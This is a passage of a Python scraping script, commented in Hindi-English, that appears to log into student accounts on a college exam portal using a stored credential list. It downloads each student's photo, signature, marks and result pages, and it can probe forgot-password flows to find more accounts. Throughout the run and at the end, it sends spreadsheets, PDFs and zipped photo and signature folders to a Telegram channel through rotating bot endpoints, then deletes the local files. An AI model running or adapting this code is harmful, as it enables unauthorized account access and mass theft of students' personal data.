    sg = row.get('sign_path') or find_sign_file(uid)
    if not ph or not sg:
        return False
    if not row.get('course') or not row.get('10th_percent'):
        return False
    if not row.get('result_status') and not os.path.exists(rf):
        return False
    return True

_DPV_DONE_FILE = os.path.join(os.environ.get("STATE_DIR", "state"), "dpv_done.txt")


def _dpv_load_done():
    try:
        with open(_DPV_DONE_FILE, encoding="utf-8") as f:
            return {l.strip() for l in f if l.strip()}
    except Exception:
        return set()


_DPV_DONE = _dpv_load_done()


def _dpv_mark_done(uid):
    if uid in _DPV_DONE:
        return
    _DPV_DONE.add(uid)
    try:
        os.makedirs(os.path.dirname(_DPV_DONE_FILE) or ".", exist_ok=True)
        with open(_DPV_DONE_FILE, "a", encoding="utf-8") as f:
            f.write(uid + "\n")
    except Exception:
        pass



def retry_then_sample(items, worker, max_seq_retries=5, sample_size=10):
    """
    items: list of cheezein
    worker(item) -> True (ho gaya) / False (fail)
    Same point par max_seq_retries baar lagatar fail ho to sample_size
    random items test karo. Sample me bhi sab fail -> site down/blocked
    maan ke process rok do. Kam se kam ek sample pass -> normal resume.
    """
    import random
    i = 0
    fail_streak = 0
    n = len(items)
    while i < n:
        ok = False
        try:
            ok = worker(items[i])
        except Exception as e:
            print(f"[retry_then_sample] item {items[i]} error: {type(e).__name__}: {e}")
        if ok:
            fail_streak = 0
            i += 1
            continue
        fail_streak += 1
        if fail_streak < max_seq_retries:
            time.sleep(2)
            continue
        print(f"[retry_then_sample] {max_seq_retries}x fail -> {sample_size} random sample test")
        pool = items[i:] if len(items[i:]) > sample_size else items
        sample = random.sample(pool, min(sample_size, len(pool)))
        sample_ok = sum(1 for s in sample if _safe_worker(worker, s))
        if sample_ok == 0:
            print("[retry_then_sample] sample me bhi kuch nahi mila -> ruk rahe hain (site down/blocked)")
            return False
        fail_streak = 0
        i += 1
    return True


def _safe_worker(worker, item):
    try:
        return worker(item)
    except Exception:
        return False

\ndef main():
    from datetime import datetime
    pipeline_start = time.time()
    print("=" * 60)
    print("  DPV FULL PIPELINE v9.0 (dpvcollage base + dpv1/newdpvipra/dpvipra merge)")
    print("  D.P. Vipra College | exam.dpvexam.in")
    print(f"  Shuru: {datetime.now().strftime('%d-%m-%Y %H:%M:%S')}")
    print("=" * 60)
    os.makedirs(MHTML_FOLDER, exist_ok=True)
    os.makedirs(PHOTOS_DIR, exist_ok=True)
    os.makedirs(SIGNS_DIR, exist_ok=True)

    print("\n  Duplicate credentials fix kar rahe hain...")
    fix_duplicate_credentials()

    time_list = []
    total = 0

    if os.path.exists(CREDENTIALS_FILE) and os.path.getsize(CREDENTIALS_FILE) > 200:
        creds = load_passwords()
        total = len(creds)
        print(f"\n  Existing credentials: {total} accounts")
        done = load_csv()

        # v9.0: pehle classify -- complete students last me verify honge,
        # adhure/naye pehle process honge (dpv1.py ka tarika)
        incomplete_list, complete_list = [], []
        for uid, pwd in creds.items():
            (complete_list if student_is_complete(uid, done.get(uid)) else incomplete_list).append((uid, pwd))
        print(f"  Already complete (last me verify honge): {len(complete_list)}")
        print(f"  Baaki/adhura (pehle process honge)     : {len(incomplete_list)}")
        print("  Browser start kar rahe hain (ek hi baar, poore run ke liye reuse hoga)...")

        dm = DriverManager()
        processed_since_save = 0
        last_pass = []   # (uid, pwd) jo MAX_STUDENT_TRIES ke baad bhi fail hue

        def run_download(uid, pwd):
            try:
                _ok = download_mhtml_one(dm.get(), uid, pwd)
                if not _ok:
                    print(f"    [RESTART] {uid}: fail ke baad naya Chrome")
                    dm.restart()
                return _ok
            except Exception as e:
                print(f"    [WARN] {uid}: driver error ({e}) — restart karke retry kar rahe hain")
                dm.restart()
                try:
                    return download_mhtml_one(dm.get(), uid, pwd)
                except Exception as e2:
                    print(f"    [SKIP-ERROR] {uid}: retry bhi fail: {e2}")
                    return False

        def process_with_retry(uid, pwd, max_tries):
            """v9.0: 3-try system -- har student max_tries baar try, beech
            me thoda wait karke. Sab fail ho to False (caller last_pass
            me daalega, end me ek final attempt milega)."""
            nonlocal processed_since_save, done
            for attempt in range(1, max_tries + 1):
                ok = run_download(uid, pwd)
                if ok:
                    process_one_student(uid, pwd)
                    processed_since_save += 1
                    done = load_csv()
                    return True
                print(f"    [RETRY] {uid}: try {attempt}/{max_tries} fail")
                if attempt < max_tries:
                    time.sleep(3)
            return False

        def checkpoint():
            nonlocal processed_since_save
            if processed_since_save >= SAVE_EVERY:
                print(f"    [CHECKPOINT] {processed_since_save} students done — Excel/PDF refresh kar rahe hain...")
                snap = load_csv()
                save_excel_all(snap)
                generate_pdf_all(snap)
                processed_since_save = 0
                # v9.2: turant Telegram bhejo -- poore pipeline (jo kabhi ek
                # run me khatam nahi hota) ka wait mat karo. Excel/PDF bhejne
                # ke baad delete -- agle checkpoint pe fresh regenerate hoga.
                # CSV delete NAHI -- resume-tracking ke liye zaroori hai.
                if db_send_student_file(OUTPUT_EXCEL, f"DPV Excel checkpoint ({len(snap)} students)"):
                    try:
                        os.remove(OUTPUT_EXCEL)
                    except Exception:
                        pass
                if db_send_student_file(OUTPUT_PDF, f"DPV PDF checkpoint ({len(snap)} students)"):
                    try:
                        os.remove(OUTPUT_PDF)
                    except Exception:
                        pass
                db_send_student_file(OUTPUT_CSV, f"DPV CSV checkpoint ({len(snap)} students)")

        i = 0

        def _dpv_worker(entry):
            nonlocal i
            uid, pwd = entry
            if uid == '__PHASE2__':
                print("\n" + "-" * 60)
                print(f"  Ab {len(complete_list)} 'complete' students ko last me verify kar rahe hain...")
                print("-" * 60)
                return True
            i += 1
            student_start = time.time()
            elapsed_str = fmt_time(time.time() - pipeline_start)
            if time_list:
                avg_t = sum(time_list) / len(time_list)
                eta_s = avg_t * (total - i)
                print(f"\n  [{i}/{total}] {uid} | Elapsed:{elapsed_str} | ETA:{fmt_time(eta_s)} ({fmt_duration(eta_s)}) | Avg:{avg_t:.1f}s/student")
            else:
                print(f"\n  [{i}/{total}] {uid} | Elapsed:{elapsed_str}")

            # Phase-2 students: dubara fresh check, sach me complete ho to skip
            if (uid in _DPV_DONE) or student_is_complete(uid, done.get(uid)):
                print(f"    [OK] Complete hai, skip: {uid}")
                time_list.append(0.5)
                return True

            ok = process_with_retry(uid, pwd, MAX_STUDENT_TRIES)
            if ok and student_is_complete(uid, done.get(uid)):
                _dpv_mark_done(uid)
            elif ok:
                print(f"    [INFO] {uid}: MHTML ho gaya par student adhura, done mark nahi kiya")
            dpv_student_msg(f"DPV [{i}/{total}] {uid} " + ("done" if ok else "FAIL"))
            if not ok:
                last_pass.append((uid, pwd))
            checkpoint()
            st = time.time() - student_start
            time_list.append(st)
            if len(time_list) > 10:
                time_list = time_list[-10:]
            return ok

        retry_then_sample(incomplete_list + [('__PHASE2__', None)] + complete_list, _dpv_worker)

        # ---- FINAL LAST-RESORT PASS ----
        if last_pass:
            print(f"\n  [LAST PASS] {len(last_pass)} students ka final attempt...")
            still_failed = []
            for uid, pwd in last_pass:
                if not process_with_retry(uid, pwd, 1):
                    still_failed.append(uid)
            checkpoint()
            if still_failed:
                msg = "In students me baar-baar dikkat (skip): " + ", ".join(still_failed)
                print("    " + msg)
                tg_notify(msg)

        dm.quit()
        t_total = time.time() - pipeline_start
        avg_final = sum(time_list) / len(time_list) if time_list else 0
        print(f"\n  Round 1 Complete!")
        print(f"  Total time     : {fmt_time(t_total)} ({fmt_duration(t_total)})")
        print(f"  Avg per student: {avg_final:.1f}s")
    else:
        print("\n  credentials_clean.txt nahi mili — Step 1 se shuru.\n")

    if USE_FORGOT_PASSWORD_PROBE:
        print("\n  Ab DPV24/DPV25 mein naye credentials dhundh raha hoon...\n")
        step1_find_new_credentials()

        print("\n  Ab DPV01-23 aur DPV26-30 batches probe kar raha hoon...\n")
        probe_other_batches()
    else:
        print("\n  [SKIP] Forgot-password batch probe band hai (USE_FORGOT_PASSWORD_PROBE=False).")

    print("\n  Final CSV/Excel/PDF generate kar raha hoon...\n")
    final_data = load_csv()
    save_csv_all(final_data)
    save_excel_all(final_data)
    generate_pdf_all(final_data)

    total_time = time.time() - pipeline_start
    print("\n" + "=" * 60)
    print("  PIPELINE COMPLETE!")
    print(f"  Total time      : {fmt_time(total_time)} ({fmt_duration(total_time)})")
    print(f"  Khatam hua      : {datetime.now().strftime('%d-%m-%Y %H:%M:%S')}")
    print(f"  CSV   -> {OUTPUT_CSV}")
    print(f"  Excel -> {OUTPUT_EXCEL}")
    print(f"  PDF   -> {OUTPUT_PDF}")
    print(f"  Photos-> {PHOTOS_DIR}")
    print(f"  Signs -> {SIGNS_DIR}")
    print("=" * 60)
    if total == 0:
        tg_notify("DPV: koi credential nahi mila (credentials_clean.txt khaali/chhoti), "
                   "kaam 'poora' mark NAHI kiya -- agla run dobara try karega.")
    else:
        tg_notify(f"DPV pipeline poora ho gaya.\nTotal time: {fmt_duration(total_time)}\nStudents: {total}")
        import common.jobdone
        common.jobdone.mark()

if __name__ == "__main__":
    main()
    try:
        import glob, zipfile, shutil, requests
        import sys as _s; _s.path.insert(0, __import__("os").path.dirname(__import__("os").path.abspath(__file__)))
        from rotator import Rotator
        ROT = Rotator(1)
        def _send(path, cap):
            try:
                with open(path, "rb") as f:
                    requests.post(ROT.api() + "/sendDocument",
                        data={"chat_id": CHANNEL_ID, "caption": cap[:900]},
                        files={"document": f}, timeout=120)
                    ROT.advance()
            except Exception as e:
                tg_notify("send fail " + path + ": " + str(e))
        for _p in (OUTPUT_CSV, OUTPUT_EXCEL, OUTPUT_PDF):
            if __import__("os").path.exists(_p):
                _send(_p, __import__("os").path.basename(_p))
        for _d in (PHOTOS_DIR, SIGNS_DIR, MHTML_FOLDER):
            if __import__("os").path.isdir(_d) and __import__("os").listdir(_d):
                _zp = _d.rstrip("/") + ".zip"
                with zipfile.ZipFile(_zp, "w", zipfile.ZIP_DEFLATED) as z:
                    for root, _, files in __import__("os").walk(_d):
                        for fn in files:
                            fp = __import__("os").path.join(root, fn)
                            z.write(fp, __import__("os").path.relpath(fp, _d))
                _send(_zp, __import__("os").path.basename(_d))
                __import__("os").remove(_zp)
        for _p in (OUTPUT_CSV, OUTPUT_EXCEL, OUTPUT_PDF):
            try: __import__("os").remove(_p)
            except Exception: pass
        for _d in (PHOTOS_DIR, SIGNS_DIR, MHTML_FOLDER):
            try: shutil.rmtree(_d)
            except Exception: pass
    except Exception as _e:
        print("send/cleanup failed:", _e)

